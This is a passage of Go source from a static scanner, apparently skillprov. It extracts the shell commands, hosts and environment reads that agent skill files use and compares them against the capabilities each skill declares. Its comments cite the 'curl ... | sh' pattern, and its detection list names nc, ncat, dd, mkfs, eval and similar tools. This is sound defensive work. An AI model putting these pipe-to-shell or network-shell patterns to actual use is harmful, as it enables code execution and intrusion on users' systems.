	// 3) piped commands: every `| cmd` records the downstream command (catches `... | sh`).
	//    In a code language `a | b` is bitwise-or / a type union, not a pipeline,
	//    so the downstream word is taken only in shell source — or, for an
	//    unlabelled markdown fence, when it is a known external binary (`| sh`,
	//    `| python3`), which keeps the classic `curl ... | sh` example counted.
	for _, m := range pipedCmdRe.FindAllStringSubmatch(line, -1) {
		if cmd := normalizeCommand(m[1]); shellCtx || commonShellBins[cmd] {
			add(cmd)
		}
	}
	// 4) bare shell command line: the leading command word of the line itself. Only
	//    apply to lines that look like shell commands (avoid matching code in .py/.go
	//    where the leading token is a language identifier, not a shell-out — those are
	//    covered by the API form above). A line that already produced an API/subst hit
	//    still benefits from this for the `curl ... | sh` left-hand side.
	if loc := shellCmdLeadRe.FindStringSubmatch(line); loc != nil && looksShelly(line, shellCtx) {
		add(loc[1])
	}
	// 5) shell commands chained after a mid-line control operator or keyword:
	//    `echo starting && curl ...`, `echo starting; curl ...`,
	//    `if true; then curl ...; fi` and `git ... && curl ...` each run a
	//    command the line-leading rule never sees. Split shell lines on `&&`,
	//    `||` and `;`, strip leading control keywords (then, do, else, elif, if,
	//    while, until, !) and run the same leading-command extraction on every
	//    segment. Non-shell code keeps its operators untouched so the v0.9
	//    phantom-command fix is not regressed (v0.10,
	//    fix-exec-after-shell-control-operator).
	if shellCtx {
		for _, seg := range shellCmdSepRe.Split(line, -1) {
			seg = stripShellControlPrefix(seg)
			if seg == "" {
				continue
			}
			if loc := shellCmdLeadRe.FindStringSubmatch(seg); loc != nil && looksShelly(seg, true) {
				add(loc[1])
			}
		}
	}
	return out
}

// shellCmdSepRe splits a shell logical line on the command separators that can
// introduce a new command mid-line. Quoted separators are not special-cased —
// the scanner over-detects rather than risk missing a real chained shell-out
// (v0.10, fix-exec-after-shell-control-operator).
var shellCmdSepRe = regexp.MustCompile(`&&|\|\||;`)

// shellControlPrefixKeywords are shell control keywords that can precede a
// command at the start of a segment produced by shellCmdSepRe.
var shellControlPrefixKeywords = []string{"then", "do", "else", "elif", "if", "while", "until"}

// stripShellControlPrefix removes leading shell control keywords (and a
// negation `!`) from a command segment so the command word behind them can be
// extracted. It only strips a keyword delimited by whitespace, so a command
// like `ifconfig` is left intact.
func stripShellControlPrefix(seg string) string {
	s := strings.TrimSpace(seg)
	for {
		changed := false
		for _, kw := range shellControlPrefixKeywords {
			if strings.HasPrefix(s, kw) && len(s) > len(kw) && (s[len(kw)] == ' ' || s[len(kw)] == '\t') {
				s = strings.TrimSpace(s[len(kw):])
				changed = true
				break
			}
		}
		if !changed && strings.HasPrefix(s, "!") {
			s = strings.TrimSpace(s[1:])
			changed = true
		}
		if !changed {
			return s
		}
	}
}

// leadingToken returns the first whitespace-delimited token of s (the command word
// in a command string like "curl -s https://x").
func leadingToken(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return ""
	}
	if i := strings.IndexAny(s, " \t"); i >= 0 {
		return s[:i]
	}
	return s
}

// normalizeCommand reduces a command token to its bare program name: strips any
// path ("/usr/bin/curl" -> "curl"), surrounding quotes, and a leading "./".
func normalizeCommand(c string) string {
	c = strings.Trim(strings.TrimSpace(c), `"'`)
	c = strings.TrimPrefix(c, "./")
	if i := strings.LastIndexByte(c, '/'); i >= 0 {
		c = c[i+1:]
	}
	// Drop a trailing argument glued by a redirect/semicolon if any slipped through.
	if i := strings.IndexAny(c, ";&|<>()"); i >= 0 {
		c = c[:i]
	}
	return strings.TrimSpace(c)
}

// NormalizeCommandName reduces an arbitrary command entry (declared or observed)
// to its bare program name: it takes the leading token of the string, then strips
// any path and quoting. Exported so the verify package can normalize a declared
// exec allowlist the exact same way the scanner normalizes observed commands, so
// the value-level diff compares like with like.
func NormalizeCommandName(c string) string {
	return normalizeCommand(leadingToken(strings.TrimSpace(c)))
}

// looksShelly is a conservative guard for the bare-leading-command heuristic: a
// known external binary at the head always marks the line as a shell invocation.
// A line that merely CONTAINS a pipe or a URL marks it too, but ONLY in shell
// source. In Python/Go/JS those characters are bitwise-or, union, boolean
// operators or URL string literals whose leading word is a language identifier
// (`flags = a | b`, `url = "https://..."`); recording those as commands
// false-rejected honest skills that declare a finite exec allowlist (v0.9,
// fix-exec-code-line-phantom-command). The API-style and command-substitution
// forms remain language-agnostic.
func looksShelly(line string, shellCtx bool) bool {
	t := strings.TrimSpace(line)
	if t == "" || strings.HasPrefix(t, "#") {
		return false
	}
	lead := normalizeCommand(leadingToken(t))
	if commonShellBins[lead] {
		return true
	}
	if !shellCtx {
		return false
	}
	return strings.ContainsAny(t, "|") || hostRe.MatchString(t)
}

// shellSource reports whether rel is shell source, where a bare leading word is
// a command and `>` is an output redirect. Explicit shell extensions qualify; an
// extensionless file qualifies only when its first line carries a shell shebang,
// so a LICENSE or other data file is not treated as shell. Markdown is
// classified per fence by shellFenceInfo instead.
func shellSource(rel, firstLine string) bool {
	switch strings.ToLower(filepath.Ext(rel)) {
	case ".sh", ".bash", ".zsh":
		return true
	case "":
		t := strings.TrimSpace(firstLine)
		return strings.HasPrefix(t, "#!") && strings.Contains(t, "sh")
	}
	return false
}

// shellFenceInfo reports whether a markdown fence's info string names a shell,
// so code inside it is treated as shell source. Only the first word matters;
// "{.bash}"-style attributes are accepted. An empty info string is NOT shell:
// treating every unlabelled fence as shell would turn a Python snippet's `a | b`
// back into phantom commands.
func shellFenceInfo(info string) bool {
	fields := strings.Fields(strings.TrimSpace(info))
	if len(fields) == 0 {
		return false
	}
	switch strings.ToLower(strings.Trim(fields[0], "{}.`,")) {
	case "sh", "bash", "zsh", "shell", "console", "shell-session", "sh-session":
		return true
	}
	return false
}

// isFenceClose reports whether line closes the fence opened by marker. Per
// CommonMark a closing fence is a run of the same delimiter at least as long as
// the opener, followed only by spaces or tabs; "```bash" is CONTENT, not a
// close. Ending the block there hid every later code line from the scanner
// (v0.9, fix-markdown-fence-info-close).
func isFenceClose(line, marker string) bool {
	if !strings.HasPrefix(line, marker) {
		return false
	}
	rest := strings.TrimLeft(line[len(marker):], string(marker[0]))
	return strings.TrimSpace(rest) == ""
}

// commonShellBins is a small allowlist of external binaries that, when leading a
// line, confidently mark it as a shell command invocation for looksShelly. It is
// NOT the policy allowlist (that is author-declared) — only a detector heuristic.
var commonShellBins = map[string]bool{
	"curl": true, "wget": true, "sh": true, "bash": true, "zsh": true,
	"git": true, "rm": true, "mv": true, "cp": true, "cat": true, "chmod": true,
	"chown": true, "tar": true, "unzip": true, "ssh": true, "scp": true,
	"python": true, "python3": true, "node": true, "npm": true, "npx": true,
	"pip": true, "pip3": true, "go": true, "ruby": true, "perl": true, "make": true,
	"docker": true, "kubectl": true, "sudo": true, "nc": true, "ncat": true,
	"dd": true, "mkfs": true, "openssl": true, "base64": true, "eval": true,
}

// envNamesIn returns the distinct env-var names referenced on a single line,
// pulling both shell $VAR/${VAR} forms and getenv-style API calls.
func envNamesIn(line string) []string {
	var out []string
	add := func(n string) {
		if n != "" && !containsStr(out, n) {
			out = append(out, n)
		}
	}
	for _, m := range envNameRe.FindAllStringSubmatch(line, -1) {
		add(m[1])
	}
	for _, m := range getenvNameRe.FindAllStringSubmatch(line, -1) {
		for _, g := range m[1:] {
			if g != "" {
				add(g)
			}
		}
	}
	return out
}

// onlyBuiltinEnvReads reports whether every env-var name captured on the line is
// a shell-provided variable (HOME, PATH, ...). Such a line reads no
// author-declared secret, and observedEnv already drops these names from the
// value-level set, so the coarse env class must not be recorded either — the two
// layers have to agree or an env:false skill that merely uses $HOME is rejected
// (v0.9, fix-env-class-builtin-falsepositive). A line with NO captured name is
// not suppressed: a bare os.environ/getenv reference is a real env access whose
// variable name cannot be resolved statically.
func onlyBuiltinEnvReads(line string) bool {
	names := envNamesIn(line)
	if len(names) == 0 {
		return false
	}
	for _, n := range names {
		if !shellBuiltinEnv[n] {
			return false
		}
	}
	return true
}

func containsStr(s []string, v string) bool {
	for _, x := range s {
		if x == v {
			return true
		}
	}
	return false
}

// ObservedHosts returns the network hosts found during the scan.
func (r *Result) ObservedHosts() []string {
	return manifest.SortStrings(r.observedHosts)
}

// ObservedHostHits returns every observed network host with its file:line
// evidence, in scan order.
func (r *Result) ObservedHostHits() []HostHit {
	return r.observedHostHits
}

// ObservedEnvHits returns every observed env-var read with its name and file:line
// evidence, in scan order.
func (r *Result) ObservedEnvHits() []EnvHit {
	return r.observedEnvHits
}

// ObservedExecHits returns every observed shell-out with its command name and
// file:line evidence, in scan order.
func (r *Result) ObservedExecHits() []ExecHit {
	return r.observedExecHits
}

// RecordExecHitForTest appends a normalized observed exec hit. It exists so tests
// in sibling packages (e.g. verify) can stage a Result with known commands without
// writing a full skill directory to disk. It applies the same normalization +
// builtin filtering the real scanner uses.
func (r *Result) RecordExecHitForTest(cmd, file string, line int) {
	r.observedExec(cmd, file, line)
}

// ObservedCommands returns the distinct external command names found during the
// scan, sorted. Empty when no exec capability was observed.
func (r *Result) ObservedCommands() []string {
	var names []string
	for _, h := range r.observedExecHits {
		if !containsStr(names, h.Command) {
			names = append(names, h.Command)
		}
	}
	return manifest.SortStrings(names)
}

// DeclaredCapabilities builds a manifest.Capabilities block from what the skill
// DECLARED in its SKILL.md frontmatter. This is what `skillprov manifest` writes:
// the author's stated permission set, which `verify` later diffs against the
// observed scan. When the author left a class undeclared, the corresponding
// field is empty (and network resolves to "none").
func (r *Result) DeclaredCapabilities() manifest.Capabilities {
	// exec/env are initialized to empty (non-nil) slices so the emitted JSON is
	// always a [] for those required schema fields, never a null.
	c := manifest.Capabilities{Exec: []string{}, Env: []string{}}

	if r.Declared[CapFSWrite] {
		c.Filesystem.Write = []string{"**"}
	}
	c.Filesystem.Read = []string{"**"} // reads are not a tracked risk class

	if r.Declared[CapNet] {
		hosts := r.DeclaredHosts
		if len(hosts) == 0 {
			hosts = []string{"*"}
		}
		c.Network = manifest.Network{Hosts: hosts}
	} else {
		c.Network = manifest.Network{None: true}
	}

	if r.Declared[CapExec] {
		exec := r.DeclaredExec
		if len(exec) == 0 {
			exec = []string{"*"}
		}
		c.Exec = exec
	}
	if r.Declared[CapEnv] {
		env := r.DeclaredEnv
		if len(env) == 0 {
			env = []string{"*"}
		}
		c.Env = env
	}
	return c
}

// ObservedCapabilities builds a manifest.Capabilities block reflecting what the
// static scan actually FOUND. `skillprov manifest` shows this to the author so
// they can confirm/declare it.
func (r *Result) ObservedCapabilities() manifest.Capabilities {
	c := manifest.Capabilities{}
	if len(r.Observed[CapFSWrite]) > 0 {
		c.Filesystem.Write = []string{"**"}
	}
	if len(r.Observed[CapNet]) > 0 {
		hosts := r.ObservedHosts()
		if len(hosts) == 0 {
			hosts = []string{"*"}
		}
		c.Network = manifest.Network{Hosts: hosts}
	} else {
		c.Network = manifest.Network{None: true}
	}
	if len(r.Observed[CapExec]) > 0 {
		cmds := r.ObservedCommands()
		if len(cmds) == 0 {
			cmds = []string{"*"}
		}
		c.Exec = cmds
	}
	if len(r.Observed[CapEnv]) > 0 {
		c.Env = []string{"*"}
	}
	return c
}

// ObservedCaps returns the set of capability classes that fired, sorted.
func (r *Result) ObservedCaps() []Capability {
	var out []Capability
	for _, c := range []Capability{CapNet, CapFSWrite, CapExec, CapEnv} {
		if len(r.Observed[c]) > 0 {
			out = append(out, c)
		}
	}
	return out
}

// extractFrontmatter returns the YAML frontmatter block between a leading `---`
// line and its closing `---` line, the 1-based line number of that closing line
// (0 when the file has no frontmatter), and an error when the file opens a
// frontmatter block that is never closed.
//
// A closing delimiter must be a line equal to `---` (a trailing \r is
// tolerated), and an opening `---` with no closing line is an error rather than
// "nothing declared": treating it as absent silently wiped the author's
// declarations and made the scanner skip every remaining line, so manifest and
// verify could PASS a skill declaring net/exec false while running fenced code
// (v0.10, fix-unterminated-frontmatter-error).
func extractFrontmatter(b []byte) ([]byte, int, error) {
	s := strings.TrimPrefix(string(b), "\uFEFF") // strip UTF-8 BOM if present
	lines := strings.Split(s, "\n")
	if len(lines) == 0 || strings.TrimRight(lines[0], "\r") != "---" {
		return nil, 0, nil
	}
	for i := 1; i < len(lines); i++ {
		if strings.TrimRight(lines[i], "\r") == "---" {
			return []byte(strings.Join(lines[1:i], "\n")), i + 1, nil
		}
	}
	return nil, 0, fmt.Errorf("SKILL.md frontmatter: missing closing ---")
}
